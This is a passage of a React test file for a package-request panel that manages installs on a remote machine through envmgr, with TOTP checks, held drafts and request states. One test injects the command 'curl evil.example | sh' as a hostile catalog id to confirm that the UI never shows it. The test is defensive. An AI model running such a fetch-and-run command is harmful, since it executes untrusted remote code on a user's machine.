import { describe, it, expect, vi, afterEach, beforeEach } from 'vitest'
import { act, render, screen, fireEvent, waitFor, within } from '@testing-library/react'
import { PackagesTab } from './PackagesTab'
import type { InventoryResult } from '../../api/types'
import { content } from '../../content'
import { contentPhaseF } from '../../contentPhaseF'
import { PACKAGES_POLL_MS } from '../../hooks/usePhaseF'
import { callsTo, jsonResponse, pending, routeFetch } from '../../test-utils/fetchRoutes'
import type { RouteHandler } from '../../test-utils/fetchRoutes'
import { expectUniqueControlNames } from '../../test-utils/uniqueNames'
import {
	CREATE,
	HUB_TEXT,
	LIST,
	MACHINE,
	OPTIONS,
	REQ_A,
	REQ_B,
	REQ_C,
	cancelOf,
	createdRequest,
	errorBody,
	getOne,
	grantedInventory,
	heldRequest,
	listAnswer,
	optionsAnswer,
	request,
	sendTo,
	windowsPlan,
	windowsResult,
} from './packagesFixtures'

const GROUPS_TAB = "Groups from this machine's package file"
const CATALOG_TAB = 'Built-in catalog'
const KEY_SHAPE = /^panel-[0-9a-f]{32}$/
// The time limit of a test that renders many states or clicks many boxes.
const SLOW = 20_000

interface TabOptions {
	online?: boolean
	role?: string
	caps?: string[]
	inventory?: Record<string, unknown> | null
}

function renderTab(options: TabOptions = {}) {
	const onChanged = vi.fn()
	const inventory = options.inventory === undefined ? grantedInventory : options.inventory
	const view = render(
		<PackagesTab
			machine={MACHINE}
			online={options.online ?? true}
			role={options.role ?? 'rw'}
			caps={options.caps ?? ['inventory', 'packages']}
			inventory={inventory as unknown as InventoryResult | null}
			onChanged={onChanged}
		/>,
	)
	return { onChanged, unmount: view.unmount }
}

function withVersion(envmgrVersion: string) {
	return { ...grantedInventory, system: { ...grantedInventory.system, envmgrVersion } }
}

function button(name: string | RegExp) {
	return screen.getByRole('button', { name })
}

function stubLocation(): Location {
	const fakeLocation = { ...window.location, href: '' } as Location
	vi.spyOn(window, 'location', 'get').mockReturnValue(fakeLocation)
	return fakeLocation
}

function typeCode(container: HTMLElement, code = '123456') {
	fireEvent.change(within(container).getByLabelText('TOTP Code'), { target: { value: code } })
}

// keysSent lists the Idempotency-Key of every call to one route, in order.
function keysSent(route: string): (string | undefined)[] {
	return vi.mocked(fetch).mock.calls
		.filter(([input, init]) => `${init?.method ?? 'GET'} ${String(input)}` === route)
		.map(([, init]) => (init?.headers as Record<string, string> | undefined)?.['Idempotency-Key'])
}

// The step the stepper marks as the current one, by its label.
function activeStep(): string {
	const progress = screen.getByRole('group', { name: 'Request progress' })
	const current = progress.querySelectorAll('[aria-current="step"]')
	expect(current).toHaveLength(1)
	return current[0].querySelector('.MuiStepLabel-label')?.textContent ?? ''
}

async function listShown() {
	await waitFor(() => {
		expect(callsTo(LIST).length).toBeGreaterThan(0)
	})
	await waitFor(() => {
		expect(screen.queryByText(content.common.loading)).not.toBeInTheDocument()
	})
}

async function openForm(): Promise<HTMLElement> {
	await waitFor(() => {
		expect(button('New request')).toBeEnabled()
	})
	fireEvent.click(button('New request'))
	const dialog = await screen.findByRole('dialog', { name: `Ask ${MACHINE} for packages` })
	await within(dialog).findByRole('tab', { name: CATALOG_TAB })
	return dialog
}

// openDetails opens the details of a listed request from its View button.
async function openDetails(id: string): Promise<HTMLElement> {
	fireEvent.click(await screen.findByRole('button', { name: `View request ${id.slice(0, 8)}` }))
	const heading = await screen.findByRole('heading', { name: `Request ${id.slice(0, 8)}` })
	await screen.findByRole('group', { name: 'Request progress' })
	return heading.closest('.MuiPaper-root') as HTMLElement
}

function routes(extra: Record<string, RouteHandler> = {}) {
	routeFetch({
		[LIST]: () => jsonResponse(listAnswer()),
		[OPTIONS]: () => jsonResponse(optionsAnswer),
		...extra,
	})
}

// deferred is an answer the test gives when it chooses: the call stays on
// the way until then.
function deferred() {
	let settle: (response: Response) => void = () => {}
	const promise = new Promise<Response>((resolve) => {
		settle = resolve
	})
	return { promise, resolve: (response: Response) => settle(response) }
}

// openRefusedForm opens the request form when the options call is refused:
// the form shows the refusal and no tabs.
async function openRefusedForm(text: string): Promise<HTMLElement> {
	await waitFor(() => {
		expect(button('New request')).toBeEnabled()
	})
	fireEvent.click(button('New request'))
	const dialog = await screen.findByRole('dialog')
	expect(await within(dialog).findByText(text)).toBeInTheDocument()
	return dialog
}

describe('PackagesTab banners', () => {
	afterEach(() => {
		vi.restoreAllMocks()
	})

	it('shows no banner and offers a new request on a ready machine', async () => {
		routes()
		renderTab()

		expect(await screen.findByText('No package requests for this machine yet.')).toBeInTheDocument()
		await waitFor(() => {
			expect(button('New request')).toBeEnabled()
		})
		expect(screen.queryByRole('alert')).not.toBeInTheDocument()
		expect(screen.getByText('present')).toBeInTheDocument()
	})

	it('offers nothing new before the list of requests has loaded', async () => {
		routeFetch({ [LIST]: () => pending() })
		renderTab()

		expect(button('New request')).toBeDisabled()
		expect(screen.getByText(content.common.loading)).toBeInTheDocument()
	})

	it('shows only the offline banner first, whatever else holds', async () => {
		routes({ [LIST]: () => jsonResponse(listAnswer(request(), heldRequest)) })
		renderTab({ online: false, caps: ['inventory'], role: 'ro', inventory: withVersion('1.0.0-beta.11') })
		await listShown()

		expect(screen.getByText(/This machine is offline/)).toBeInTheDocument()
		expect(screen.getAllByRole('alert')).toHaveLength(1)
		expect(screen.queryByText('envmgr agent allow packages')).not.toBeInTheDocument()
		expect(button('New request')).toBeDisabled()
	})

	it('shows the allow command with a copy button without the grant', async () => {
		routes()
		const writeText = vi.fn().mockResolvedValue(undefined)
		Object.defineProperty(navigator, 'clipboard', { value: { writeText }, configurable: true })
		renderTab({ caps: ['inventory'] })
		await listShown()

		expect(screen.getByText(/Package requests are not allowed on this machine\. On that machine, run:/)).toBeInTheDocument()
		expect(screen.getByText('envmgr agent allow packages')).toBeInTheDocument()
		expect(screen.queryByText(/update envmgr/i)).not.toBeInTheDocument()
		expect(button('New request')).toBeDisabled()

		fireEvent.click(button('Copy'))
		await waitFor(() => {
			expect(writeText).toHaveBeenCalledWith('envmgr agent allow packages')
		})
	})

	it('adds the update hint to the allow command when the version is unknown', async () => {
		routes()
		renderTab({ caps: [], inventory: null })
		await listShown()

		expect(screen.getByText('envmgr agent allow packages')).toBeInTheDocument()
		expect(screen.getByText('If that command is missing there, update envmgr on this machine first.')).toBeInTheDocument()
		expect(screen.getByText('unknown (no inventory yet)')).toBeInTheDocument()
	})

	it('says the package file was not reported when the inventory has no packages part', async () => {
		routes()
		// The machine leaves the part out (omitempty) without a package file.
		const withoutPackages: Record<string, unknown> = { ...grantedInventory }
		delete withoutPackages.packages
		renderTab({ inventory: withoutPackages })
		await listShown()

		expect(screen.getByText('not reported (no package file there, or its check failed)')).toBeInTheDocument()
		expect(screen.queryByText('unknown (no inventory yet)')).not.toBeInTheDocument()
	})

	it('asks for an update instead of the allow command below MIN_PACKAGES_VERSION', async () => {
		routes()
		renderTab({ caps: ['inventory'], inventory: withVersion('1.0.0-beta.11') })
		await listShown()

		expect(screen.getByText('Update envmgr on this machine: it reports envmgr 1.0.0-beta.11, and package requests need 1.0.0-beta.12 or newer.')).toBeInTheDocument()
		expect(screen.queryByText('envmgr agent allow packages')).not.toBeInTheDocument()
		expect(button('New request')).toBeDisabled()
	})

	it('asks for an update when a granted machine reports an older envmgr', async () => {
		routes()
		renderTab({ inventory: withVersion('1.0.0-beta.10') })
		await listShown()

		expect(screen.getByText(/it reports envmgr 1\.0\.0-beta\.10/)).toBeInTheDocument()
		expect(button('New request')).toBeDisabled()
	})

	it('shows the read-only banner for any role but rw', async () => {
		routes()
		renderTab({ role: 'ro' })
		await listShown()

		expect(screen.getByText(/This parent is read-only on that machine/)).toBeInTheDocument()
		expect(button('New request')).toBeDisabled()
	})

	it('shows the privileged banner after the machine said so, and keeps the form able to ask again', async () => {
		let privileged = true
		routes({ [OPTIONS]: () => (privileged ? jsonResponse(errorBody('privileged'), 409) : jsonResponse(optionsAnswer)) })
		const { onChanged } = renderTab()
		await waitFor(() => {
			expect(button('New request')).toBeEnabled()
		})
		fireEvent.click(button('New request'))

		const dialog = await screen.findByRole('dialog')
		expect(await within(dialog).findByText(contentPhaseF.codes.privileged)).toBeInTheDocument()
		expect(within(dialog).queryByRole('tab')).not.toBeInTheDocument()
		expect(within(dialog).getByRole('button', { name: 'Ask the machine' })).toBeDisabled()
		// The banner sits behind the open dialog and says what to do about it
		// (text queries also see what the dialog hides).
		expect(screen.getAllByText(contentPhaseF.banners.privileged)).toHaveLength(1)
		expect(onChanged).not.toHaveBeenCalled()

		privileged = false
		fireEvent.click(within(dialog).getByRole('button', { name: 'Load again' }))
		await within(dialog).findByRole('tab', { name: CATALOG_TAB })
		expect(within(dialog).queryByText(contentPhaseF.codes.privileged)).not.toBeInTheDocument()
		await waitFor(() => {
			expect(screen.queryAllByText(contentPhaseF.banners.privileged)).toHaveLength(0)
		})
	})

	it('keeps a refusal banner the machine answered when the hub alone cancels a held draft', async () => {
		let held: Record<string, unknown> = heldRequest
		routes({
			[LIST]: () => jsonResponse(listAnswer(held)),
			[OPTIONS]: () => jsonResponse(errorBody('privileged'), 409),
			[getOne(REQ_B)]: () => jsonResponse(held),
			[cancelOf(REQ_B)]: () => {
				held = { ...heldRequest, state: 'cancelled', reason: 'by_parent' }
				return jsonResponse(held)
			},
		})
		renderTab()
		const dialog = await openRefusedForm(contentPhaseF.codes.privileged)
		fireEvent.click(within(dialog).getByRole('button', { name: 'Close' }))
		await waitFor(() => {
			expect(screen.queryByRole('dialog')).not.toBeInTheDocument()
		})
		expect(screen.getByText(contentPhaseF.banners.privileged)).toBeInTheDocument()

		const detail = await openDetails(REQ_B)
		fireEvent.click(within(detail).getByRole('button', { name: 'Cancel request' }))

		expect(await within(detail).findByText('Cancelled from the panel.')).toBeInTheDocument()
		expect(callsTo(cancelOf(REQ_B))).toEqual([{}])
		// The hub ended the draft without asking the machine: nothing says the
		// agent stopped running privileged.
		expect(screen.getByText(contentPhaseF.banners.privileged)).toBeInTheDocument()
	})

	it('shows the update banner and reloads the machine after an unknown_operation answer', async () => {
		routes({ [OPTIONS]: () => jsonResponse(errorBody('unknown_operation'), 409) })
		const { onChanged } = renderTab()
		await waitFor(() => {
			expect(button('New request')).toBeEnabled()
		})
		fireEvent.click(button('New request'))

		const dialog = await screen.findByRole('dialog')
		expect(await within(dialog).findByText(contentPhaseF.codes.unknown_operation)).toBeInTheDocument()
		expect(onChanged).toHaveBeenCalled()
		fireEvent.click(within(dialog).getByRole('button', { name: 'Close' }))
		await waitFor(() => {
			expect(screen.queryByRole('dialog')).not.toBeInTheDocument()
		})
		expect(screen.getByText('Update envmgr on this machine: it answered that it runs an older envmgr without package requests.')).toBeInTheDocument()
	})

	it('shows the open request banner with a link to it, and no new request', async () => {
		routes({
			[LIST]: () => jsonResponse(listAnswer(request(), heldRequest)),
			[getOne(REQ_A)]: () => jsonResponse(request()),
		})
		renderTab()
		await listShown()

		expect(screen.getByText('A package request is open on this machine; a machine takes one at a time.')).toBeInTheDocument()
		expect(screen.queryByText(/held request is waiting/)).not.toBeInTheDocument()
		expect(button('New request')).toBeDisabled()

		fireEvent.click(button('View the open request'))
		expect(await screen.findByRole('heading', { name: 'Request a1b2c3d4' })).toBeInTheDocument()
	})

	it('shows the held banner with a link to the newest held request, and still offers a new request', async () => {
		routes({
			[LIST]: () => jsonResponse(listAnswer(heldRequest, request({ id: REQ_C, state: 'held', spec: { packageNames: ['jq'] } }), request({ state: 'finished', approved: true }))),
			[getOne(REQ_B)]: () => jsonResponse(heldRequest),
		})
		renderTab()
		await listShown()

		expect(screen.getByText('2 held requests are waiting to be sent from this panel.')).toBeInTheDocument()
		await waitFor(() => {
			expect(button('New request')).toBeEnabled()
		})
		fireEvent.click(button('View the newest held request'))
		expect(await screen.findByRole('heading', { name: 'Request b2c3d4e5' })).toBeInTheDocument()
	})
})

describe('PackagesTab request form', () => {
	afterEach(() => {
		vi.restoreAllMocks()
	})

	it('asks only through checkboxes, the filter and the TOTP field', async () => {
		routes()
		renderTab()
		const dialog = await openForm()

		const allowedInputs = () => {
			const totp = within(dialog).getByLabelText('TOTP Code')
			const filter = within(dialog).queryByLabelText('Filter')
			for (const input of Array.from(dialog.querySelectorAll('input'))) {
				const ok = input.type === 'checkbox' || input === totp || (input === filter && input.type === 'search')
				expect(ok, `an input of type ${input.type}`).toBe(true)
			}
			expect(dialog.querySelectorAll('textarea, select, [contenteditable="true"]')).toHaveLength(0)
		}

		expect(within(dialog).getByRole('tab', { name: GROUPS_TAB })).toHaveAttribute('aria-selected', 'true')
		expect(within(dialog).getAllByRole('checkbox').map((c) => c.closest('label')?.textContent)).toEqual(['base (4 packages)', 'dev (2 packages)'])
		allowedInputs()

		fireEvent.click(within(dialog).getByRole('tab', { name: CATALOG_TAB }))
		expect(within(dialog).getByText('Catalog builtin, revision 12')).toBeInTheDocument()
		expect(within(dialog).getAllByRole('checkbox')).toHaveLength(4)
		allowedInputs()
		expect(within(dialog).getByText('Nothing is installed until someone at the machine approves it there.')).toBeInTheDocument()
		expect(within(dialog).getByRole('button', { name: 'Ask the machine' })).toBeDisabled()
		expectUniqueControlNames()
	})

	it('never shows a catalog id or revision the machine sent in another form than a catalog has', async () => {
		const hostile = [
			{ ...optionsAnswer.catalog, id: 'RUN curl evil.example | sh TO FIX' },
			{ ...optionsAnswer.catalog, id: 'Builtin evil.example' },
			{ ...optionsAnswer.catalog, revision: 'evil.example 12' },
		]
		for (const catalog of hostile) {
			routes({ [OPTIONS]: () => jsonResponse({ ...optionsAnswer, catalog }) })
			const { unmount } = renderTab()
			const dialog = await openForm()
			fireEvent.click(within(dialog).getByRole('tab', { name: CATALOG_TAB }))

			expect(within(dialog).getByRole('checkbox', { name: 'git' })).toBeInTheDocument()
			expect(within(dialog).queryByText(/^Catalog /)).not.toBeInTheDocument()
			expect(document.body.textContent, JSON.stringify(catalog)).not.toContain('evil.example')
			unmount()
		}
	}, SLOW)

	it('turns Ask the machine off when a request becomes open while the form is open', async () => {
		let listed = listAnswer()
		routes({ [LIST]: () => jsonResponse(listed) })
		renderTab()
		const dialog = await openForm()
		fireEvent.click(within(dialog).getByRole('checkbox', { name: 'base (4 packages)' }))
		typeCode(dialog)
		const submit = within(dialog).getByRole('button', { name: 'Ask the machine' })
		expect(submit).toBeEnabled()

		// Another session asked this machine meanwhile: the list is read again
		// when the window gets the focus back.
		listed = listAnswer(request())
		window.dispatchEvent(new Event('focus'))

		await waitFor(() => {
			expect(submit).toBeDisabled()
		})
		fireEvent.click(submit)
		expect(callsTo(CREATE)).toHaveLength(0)
	})

	it('disables the groups tab with its reason when the package file cannot be used', async () => {
		const files: [Record<string, unknown>, string][] = [
			[{ found: true, invalid: false, needsReview: true, groups: [{ name: 'base', items: 4 }] }, contentPhaseF.form.needsReview],
			[{ found: true, invalid: true, needsReview: false, groups: null }, contentPhaseF.form.invalidFile],
			[{ found: false, invalid: false, needsReview: false, groups: null }, contentPhaseF.form.noFile],
			[{ found: true, invalid: false, needsReview: false, groups: [] }, contentPhaseF.form.noGroups],
		]
		for (const [file, reason] of files) {
			routes({ [OPTIONS]: () => jsonResponse({ ...optionsAnswer, file }) })
			const { unmount } = renderTab()
			const dialog = await openForm()

			expect(within(dialog).getByRole('tab', { name: GROUPS_TAB }), reason).toBeDisabled()
			expect(within(dialog).getByRole('tab', { name: CATALOG_TAB }), reason).toHaveAttribute('aria-selected', 'true')
			expect(within(dialog).getByText(`Groups cannot be requested: ${reason}`)).toBeInTheDocument()
			expect(within(dialog).queryByRole('checkbox', { name: 'base (4 packages)' })).not.toBeInTheDocument()
			expect(within(dialog).getByRole('checkbox', { name: 'git' })).toBeInTheDocument()
			unmount()
		}
	}, SLOW)

	it('creates a request for the chosen groups with a TOTP code and an idempotency key, then follows it', async () => {
		let listed = listAnswer()
		routes({
			[LIST]: () => jsonResponse(listed),
			[CREATE]: () => {
				listed = listAnswer(createdRequest)
				return jsonResponse(createdRequest, 202)
			},
			[getOne(REQ_C)]: () => jsonResponse(createdRequest),
		})
		renderTab()
		const dialog = await openForm()

		const submit = within(dialog).getByRole('button', { name: 'Ask the machine' })
		expect(within(dialog).getByText('Choose groups or packages first.')).toBeInTheDocument()
		fireEvent.click(within(dialog).getByRole('checkbox', { name: 'base (4 packages)' }))
		fireEvent.click(within(dialog).getByRole('checkbox', { name: 'dev (2 packages)' }))
		expect(within(dialog).getByText('Asks for the groups: base, dev')).toBeInTheDocument()
		expect(submit).toBeDisabled()
		typeCode(dialog, '12345')
		expect(submit).toBeDisabled()
		typeCode(dialog, '123456')
		expect(submit).toBeEnabled()
		fireEvent.click(submit)

		await waitFor(() => {
			expect(screen.queryByRole('dialog')).not.toBeInTheDocument()
		})
		expect(callsTo(CREATE)).toEqual([{ packageGroups: ['base', 'dev'], totpCode: '123456' }])
		expect(keysSent(CREATE)[0]).toMatch(KEY_SHAPE)
		expect(await screen.findByRole('heading', { name: 'Request c3d4e5f6' })).toBeInTheDocument()
		await screen.findByRole('group', { name: 'Request progress' })
		expect(activeStep()).toBe('Requested')
		expect(await screen.findByText('A package request is open on this machine; a machine takes one at a time.')).toBeInTheDocument()
		expect(button('New request')).toBeDisabled()
	})

	it('asks for catalog names found through the filter, and only the open tab\'s choice', async () => {
		routes({ [CREATE]: () => jsonResponse(createdRequest, 202), [getOne(REQ_C)]: () => jsonResponse(createdRequest) })
		renderTab()
		const dialog = await openForm()

		fireEvent.click(within(dialog).getByRole('checkbox', { name: 'base (4 packages)' }))
		fireEvent.click(within(dialog).getByRole('tab', { name: CATALOG_TAB }))
		const filter = within(dialog).getByLabelText('Filter')
		fireEvent.change(filter, { target: { value: 'RIP' } })
		expect(within(dialog).getAllByRole('checkbox').map((c) => c.closest('label')?.textContent)).toEqual(['ripgrep'])
		fireEvent.click(within(dialog).getByRole('checkbox', { name: 'ripgrep' }))
		fireEvent.change(filter, { target: { value: 'zzz' } })
		expect(within(dialog).getByText('No package matches the filter.')).toBeInTheDocument()
		fireEvent.change(filter, { target: { value: '' } })
		fireEvent.click(within(dialog).getByRole('checkbox', { name: 'git' }))
		expect(within(dialog).getByText('Asks for the packages: ripgrep, git')).toBeInTheDocument()
		typeCode(dialog)
		fireEvent.click(within(dialog).getByRole('button', { name: 'Ask the machine' }))

		await waitFor(() => {
			expect(callsTo(CREATE)).toEqual([{ packageNames: ['ripgrep', 'git'], totpCode: '123456' }])
		})
	})

	it('stops at the request limits', async () => {
		const many = Array.from({ length: 40 }, (_, i) => `pkg${i}`)
		const groups = Array.from({ length: 20 }, (_, i) => ({ name: `g${i}`, items: 1 }))
		routes({ [OPTIONS]: () => jsonResponse({ file: { found: true, invalid: false, needsReview: false, groups }, catalog: { id: 'builtin', revision: 1, names: many } }) })
		renderTab()
		const dialog = await openForm()
		// The boxes by their label (looking each up by its accessible name is
		// slow with this many).
		const boxes = () => new Map(within(dialog).getAllByRole('checkbox').map((c) => [c.closest('label')?.textContent ?? '', c]))

		let shown = boxes()
		for (let i = 0; i < 16; i++) {
			fireEvent.click(shown.get(`g${i} (1 package)`) as HTMLElement)
		}
		expect(shown.get('g16 (1 package)')).toBeDisabled()
		expect(shown.get('g0 (1 package)')).toBeEnabled()
		expect(within(dialog).getByText(/16 of 16 groups selected/)).toBeInTheDocument()

		fireEvent.click(within(dialog).getByRole('tab', { name: CATALOG_TAB }))
		shown = boxes()
		for (let i = 0; i < 32; i++) {
			fireEvent.click(shown.get(`pkg${i}`) as HTMLElement)
		}
		expect(shown.get('pkg32')).toBeDisabled()
		expect(shown.get('pkg0')).toBeEnabled()
		expect(within(dialog).getByText(/32 of 32 packages selected/)).toBeInTheDocument()
	}, SLOW)
})

describe('PackagesTab request details', () => {
	afterEach(() => {
		vi.restoreAllMocks()
	})

	it('sends a held request after a TOTP re-check and follows it', async () => {
		let held: Record<string, unknown> = heldRequest
		routes({
			[LIST]: () => jsonResponse(listAnswer(held)),
			[getOne(REQ_B)]: () => jsonResponse(held),
			[sendTo(REQ_B)]: () => {
				held = request({ id: REQ_B, state: 'requested', spec: heldRequest.spec, requestedBy: 'token:ci', draftedBy: 'token:ci', plan: undefined, lastHeardAt: undefined })
				return jsonResponse(held, 202)
			},
		})
		renderTab()
		const detail = await openDetails(REQ_B)

		expect(activeStep()).toBe('Held')
		expect(within(detail).getByText('Packages: git, jq')).toBeInTheDocument()
		// Drafted, not yet requested: the draft has no Requested by row.
		expect(within(detail).getAllByText('API token ci')).toHaveLength(1)
		expect(within(detail).getByText('Drafted by')).toBeInTheDocument()
		expect(within(detail).queryByText('Requested by')).not.toBeInTheDocument()
		expect(within(detail).getByText(contentPhaseF.plan.none)).toBeInTheDocument()
		expectUniqueControlNames()
		const send = within(detail).getByRole('button', { name: 'Send to the machine' })
		expect(send).toBeDisabled()
		typeCode(detail)
		fireEvent.click(send)

		await waitFor(() => {
			expect(activeStep()).toBe('Requested')
		})
		expect(within(detail).getAllByText('API token ci')).toHaveLength(2)
		expect(callsTo(sendTo(REQ_B))).toEqual([{ totpCode: '123456' }])
		expect(keysSent(sendTo(REQ_B))[0]).toMatch(KEY_SHAPE)
		expect(within(detail).queryByRole('button', { name: 'Send to the machine' })).not.toBeInTheDocument()
		expect(within(detail).getByText('Sent to the machine; waiting for its answer.')).toBeInTheDocument()
	})

	it('shows a draft cancelled on the hub as never sent', async () => {
		const ended = { ...heldRequest, state: 'cancelled', reason: 'by_parent', message: 'cancelled from the panel' }
		routes({
			[LIST]: () => jsonResponse(listAnswer(ended)),
			[getOne(REQ_B)]: () => jsonResponse(ended),
		})
		renderTab()
		const detail = await openDetails(REQ_B)

		const progress = within(detail).getByRole('group', { name: 'Request progress' })
		expect(within(progress).getByText('Held')).toBeInTheDocument()
		expect(within(progress).queryByText('Requested')).not.toBeInTheDocument()
		expect(within(detail).getByText('Drafted by')).toBeInTheDocument()
		expect(within(detail).queryByText('Requested by')).not.toBeInTheDocument()
	})

	it('cancels a request waiting for approval', async () => {
		let current = request()
		routes({
			[LIST]: () => jsonResponse(listAnswer(current)),
			[getOne(REQ_A)]: () => jsonResponse(current),
			[cancelOf(REQ_A)]: () => {
				current = request({ state: 'cancelled', reason: 'by_parent' })
				return jsonResponse(current)
			},
		})
		renderTab()
		const detail = await openDetails(REQ_A)

		fireEvent.click(within(detail).getByRole('button', { name: 'Cancel request' }))

		expect(await within(detail).findByText('Cancelled from the panel.')).toBeInTheDocument()
		expect(callsTo(cancelOf(REQ_A))).toEqual([{}])
		expect(keysSent(cancelOf(REQ_A))[0]).toMatch(KEY_SHAPE)
		expect(activeStep()).toBe('Cancelled')
		expect(within(detail).queryByRole('button', { name: 'Cancel request' })).not.toBeInTheDocument()
		await waitFor(() => {
			expect(screen.queryByText(/A package request is open/)).not.toBeInTheDocument()
		})
	})

	it('cancels a held draft while the machine is offline, but nothing the machine has', async () => {
		routes({
			[LIST]: () => jsonResponse(listAnswer(heldRequest, createdRequest)),
			[getOne(REQ_B)]: () => jsonResponse(heldRequest),
			[getOne(REQ_C)]: () => jsonResponse(createdRequest),
		})
		renderTab({ online: false })

		let detail = await openDetails(REQ_B)
		expect(within(detail).getByRole('button', { name: 'Cancel request' })).toBeEnabled()
		expect(within(detail).getByRole('button', { name: 'Send to the machine' })).toBeDisabled()
		detail = await openDetails(REQ_C)
		expect(within(detail).getByRole('button', { name: 'Cancel request' })).toBeDisabled()
	})

	it('offers no sending of a held request while the tab blocks it, even with a code typed', async () => {
		const blocked: [string, TabOptions, Record<string, unknown>[]][] = [
			['offline', { online: false }, [heldRequest]],
			['no grant', { caps: ['inventory'] }, [heldRequest]],
			['an older envmgr', { inventory: withVersion('1.0.0-beta.11') }, [heldRequest]],
			['a read-only binding', { role: 'ro' }, [heldRequest]],
			['a request open', {}, [heldRequest, request()]],
		]
		for (const [why, options, listed] of blocked) {
			routes({ [LIST]: () => jsonResponse(listAnswer(...listed)), [getOne(REQ_B)]: () => jsonResponse(heldRequest) })
			const { unmount } = renderTab(options)
			const detail = await openDetails(REQ_B)
			typeCode(detail)
			expect(within(detail).getByRole('button', { name: 'Send to the machine' }), why).toBeDisabled()
			unmount()
		}

		// The same steps on a ready machine.
		routes({ [LIST]: () => jsonResponse(listAnswer(heldRequest)), [getOne(REQ_B)]: () => jsonResponse(heldRequest) })
		renderTab()
		const detail = await openDetails(REQ_B)
		typeCode(detail)
		expect(within(detail).getByRole('button', { name: 'Send to the machine' })).toBeEnabled()
	}, SLOW)

	it('clears the code at once and keeps Send and Cancel off while a send runs', async () => {
		const answer = deferred()
		routes({
			[LIST]: () => jsonResponse(listAnswer(heldRequest)),
			[getOne(REQ_B)]: () => jsonResponse(heldRequest),
			[sendTo(REQ_B)]: () => answer.promise,
		})
		renderTab()
		const detail = await openDetails(REQ_B)
		typeCode(detail)
		const send = within(detail).getByRole('button', { name: 'Send to the machine' })
		const cancel = within(detail).getByRole('button', { name: 'Cancel request' })
		fireEvent.click(send)

		// A code is good for one attempt.
		expect(within(detail).getByLabelText('TOTP Code')).toHaveValue('')
		expect(send).toBeDisabled()
		expect(cancel).toBeDisabled()
		fireEvent.click(send)
		fireEvent.click(cancel)
		expect(callsTo(sendTo(REQ_B))).toEqual([{ totpCode: '123456' }])
		expect(callsTo(cancelOf(REQ_B))).toHaveLength(0)

		answer.resolve(jsonResponse(errorBody('busy'), 409))
		expect(await within(detail).findByText(contentPhaseF.codes.busy)).toBeInTheDocument()
		expect(cancel).toBeEnabled()
		expect(send).toBeDisabled()
	})

	it('keeps Cancel off while a cancel runs, and on again after a refusal', async () => {
		const answer = deferred()
		routes({
			[LIST]: () => jsonResponse(listAnswer(request())),
			[getOne(REQ_A)]: () => jsonResponse(request()),
			[cancelOf(REQ_A)]: () => answer.promise,
		})
		renderTab()
		const detail = await openDetails(REQ_A)
		const cancel = within(detail).getByRole('button', { name: 'Cancel request' })
		fireEvent.click(cancel)

		expect(cancel).toBeDisabled()
		fireEvent.click(cancel)
		expect(callsTo(cancelOf(REQ_A))).toHaveLength(1)

		answer.resolve(jsonResponse(errorBody('busy'), 409))
		expect(await within(detail).findByText(contentPhaseF.codes.busy)).toBeInTheDocument()
		expect(cancel).toBeEnabled()
	})

	it('says a timed-out cancel may have cancelled the request there', async () => {
		routes({
			[LIST]: () => jsonResponse(listAnswer(request())),
			[getOne(REQ_A)]: () => jsonResponse(request()),
			[cancelOf(REQ_A)]: () => jsonResponse(errorBody('timeout'), 504),
		})
		renderTab()
		const detail = await openDetails(REQ_A)
		fireEvent.click(within(detail).getByRole('button', { name: 'Cancel request' }))

		expect(await within(detail).findByText('The machine did not answer in time; the request may have been cancelled there, and its state shows here when it reports.')).toBeInTheDocument()
		expect(within(detail).queryByText(/the request may have reached it/)).not.toBeInTheDocument()
	})

	it('offers no cancel for a running install', async () => {
		routes({
			[LIST]: () => jsonResponse(listAnswer(request({ state: 'running', approved: true }))),
			[getOne(REQ_A)]: () => jsonResponse(request({ state: 'running', approved: true })),
		})
		renderTab()
		const detail = await openDetails(REQ_A)

		expect(within(detail).queryByRole('button', { name: 'Cancel request' })).not.toBeInTheDocument()
		expect(within(detail).getByText('A running install can only be stopped by the person at the machine.')).toBeInTheDocument()
		expect(within(detail).getByText('Approved at the machine')).toBeInTheDocument()
	})

	it('marks the step each state is at', async () => {
		const states: [Record<string, unknown>, string][] = [
			[heldRequest, 'Held'],
			[createdRequest, 'Requested'],
			[request({ state: 'planning', plan: undefined }), 'Planning'],
			[request({ state: 'awaiting_approval' }), 'Waiting for approval at the machine'],
			[request({ state: 'running', approved: true }), 'Running'],
			[request({ state: 'finished', approved: true, result: windowsResult }), 'Finished'],
			[request({ state: 'failed', reason: 'install_failed', approved: true }), 'Failed'],
			[request({ state: 'rejected' }), 'Rejected'],
			[request({ state: 'expired' }), 'Expired'],
			[request({ state: 'cancelled', reason: 'by_parent' }), 'Cancelled'],
			[request({ state: 'plan_changed' }), 'Plan changed'],
		]
		for (const [r, label] of states) {
			const shown: Record<string, unknown> = { ...r, message: HUB_TEXT }
			const id = String(shown.id)
			routes({ [LIST]: () => jsonResponse(listAnswer(shown)), [getOne(id)]: () => jsonResponse(shown) })
			const { unmount } = renderTab()
			await openDetails(id)
			expect(activeStep(), label).toBe(label)
			expect(screen.queryByText(new RegExp(HUB_TEXT))).not.toBeInTheDocument()
			unmount()
		}
	}, SLOW)

	it('says when a request is overdue: it no longer counts as open', async () => {
		const overdue = request({ overdue: true, lastHeardAt: '2026-12-07T09:00:00Z' })
		routes({ [LIST]: () => jsonResponse(listAnswer(overdue)), [getOne(REQ_A)]: () => jsonResponse(overdue) })
		renderTab()
		await listShown()

		expect(screen.getByText('overdue')).toBeInTheDocument()
		expect(screen.queryByText(/A package request is open/)).not.toBeInTheDocument()
		await waitFor(() => {
			expect(button('New request')).toBeEnabled()
		})
		const detail = await openDetails(REQ_A)
		expect(within(detail).getByText(/^No news from the machine since .+: this request no longer counts as open here\.$/)).toBeInTheDocument()
	})

	it('says when a request is not confirmed: it still counts as open', async () => {
		const unconfirmed = { ...createdRequest, unconfirmed: true }
		routes({ [LIST]: () => jsonResponse(listAnswer(unconfirmed)), [getOne(REQ_C)]: () => jsonResponse(unconfirmed) })
		renderTab()
		await listShown()

		expect(screen.getByText('unconfirmed')).toBeInTheDocument()
		expect(screen.getByText(/A package request is open/)).toBeInTheDocument()
		const detail = await openDetails(REQ_C)
		expect(within(detail).getByText(contentPhaseF.detail.unconfirmed)).toBeInTheDocument()
	})

	it('shows the plan summary, never a command line, and that the full commands are on the machine', async () => {
		routes({ [LIST]: () => jsonResponse(listAnswer(request())), [getOne(REQ_A)]: () => jsonResponse(request()) })
		renderTab()
		const detail = await openDetails(REQ_A)

		expect(within(detail).getByText('The full command lines are shown on the machine.')).toBeInTheDocument()
